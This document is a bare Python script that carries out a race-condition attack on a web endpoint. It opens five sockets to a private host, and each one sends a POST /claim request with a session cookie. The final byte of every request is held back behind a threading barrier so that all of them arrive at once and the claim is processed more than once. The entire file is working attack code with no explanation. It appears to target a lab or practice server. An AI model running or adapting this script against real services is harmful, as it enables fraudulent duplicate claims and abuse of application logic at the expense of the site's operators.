#!/usr/bin/env python3
import socket, threading

HOST, PORT = "10.64.152.45", 3000
PATH   = "/claim"
COOKIE = "connect.sid=s%3AhCQKduJ-qBzAfM2ewMvnxWBQYkcVxDU7.ByCDVkz4gMeIlH6l%2BCFE4kejf3tOFYMdc%2B1lfIp87ss"
N      = 5

req = (
    f"POST {PATH} HTTP/1.1\r\n"
    f"Host: {HOST}:{PORT}\r\n"
    f"Cookie: {COOKIE}\r\n"
    f"Content-Length: 0\r\n"
    f"Connection: close\r\n"
    f"\r\n"
).encode()
head, tail = req[:-1], req[-1:]

barrier = threading.Barrier(N)
out = [None] * N

def fire(i):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(head)          # everything but the final byte
    barrier.wait()           # hold until all sockets are primed
    s.sendall(tail)          # release together
    buf = b""
    while True:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    s.close()
    status = buf.split(b"\r\n", 1)[0].decode(errors="replace")
    body   = buf.split(b"\r\n\r\n", 1)[-1].decode(errors="replace")[:200]
    out[i] = (status, body)

ts = [threading.Thread(target=fire, args=(i,)) for i in range(N)]
[t.start() for t in ts]
[t.join() for t in ts]

for i, (status, body) in enumerate(out):
    print(f"[{i}] {status}\n    {body}")
